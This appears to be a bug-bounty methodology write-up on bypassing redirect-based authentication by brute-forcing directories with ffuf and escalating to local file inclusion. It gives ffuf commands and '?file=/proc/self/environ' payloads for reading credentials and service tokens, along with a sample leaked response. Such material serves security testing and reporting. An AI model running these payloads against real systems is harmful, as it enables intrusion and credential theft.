# Redirect-Based Auth Bypass via Directory Brute Force to Expose Unauthenticated LFI

## Overview

Apps enforcing auth entirely via HTTP redirects (301/302) at root/common paths leave sub-paths unprotected. Directory brute forcing (filtering redirects) reveals paths escaping redirect-based auth wall → if exposed paths include `?file=` endpoints → escalates to unauth LFI.

**P2 chain:** auth bypass alone may be low; LFI escalation = arbitrary file read without creds.

---

## Indicators of Vulnerability

- Root of (sub)domain redirects to login/access-error
- Sub-paths not uniformly covered — some return 200
- App hosts debug, framework info, or status dashboards without auth
- Exposed endpoint accepts `file=`, `path=`, `template=` reflecting file contents

---

## Exploitation Methodology

### Step 1: Brute force directories behind redirect

```bash
# -fc filters redirects (301,302,307) and error codes
# Only paths serving content directly (200) appear in output
ffuf -w ./wordlist.txt -u https://target.example.com/FUZZ \
  -fc 301,302,307,400,401,402,403,404,410,429,500,501,502,503,504
```

Critical: brute force **without following redirects**. Most scanners follow by default → miss accessible paths.

### Step 2: Discover debug or internal dashboard

```
https://target.example.com/<discovered-dir>/
```

Look for: debug panels, framework info, admin dashboards, internal diagnostics.

### Step 3: Enumerate sub-directories

```bash
ffuf -w ./wordlist.txt -u https://target.example.com/<discovered-dir>/FUZZ \
  -fc 301,302,307,400,401,402,403,404,410,429,500,501,502,503,504
```

### Step 4: Exploit LFI parameter

```
# Process environment — leaks secrets, credentials, service tokens
https://target.example.com/<discovered-dir>/<sub-dir>?file=/proc/self/environ

# OS version
https://target.example.com/<discovered-dir>/<sub-dir>?file=/proc/version
```

---

## Example Requests

```http
GET /<discovered-dir>/<sub-dir>?file=/proc/self/environ HTTP/1.1
Host: target.example.com
```

```
HTTP/1.1 200 OK
HOME=/root
SERVICE_ACCOUNT=internal-svc-account@example.iam
DB_PASSWORD=...
```

---

## Validation

1. Confirm root redirects unauth visitors (capture 302)
2. Show brute-force-discovered path returns 200 with no auth headers/cookies
3. Demonstrate `?file=` reading `/proc/self/environ` — highlight creds, tokens, internal hostnames
4. Load-balanced: multiple requests show varying hostname/env → proves LFI hits live production nodes

---

## Key Takeaways

- **Redirect-based auth ≠ path-complete auth.** Sub-paths unguarded. Always brute force before following redirects.
- **`-fc 301,302` = key ffuf filter** for this pattern.
- **Low + low = high.** Auth bypass + LFI on debug endpoint = critical. Always escalate.
- **Debug dashboards = common escalation.** Framework info pages, health-check endpoints frequently in production with file-serving.
- **`/proc/self/environ` = highest-value LFI target** — service accounts, API keys, internal endpoint URLs.
- Wordlists: SecLists `raft-large-directories.txt`, `jhaddix/all.txt`.
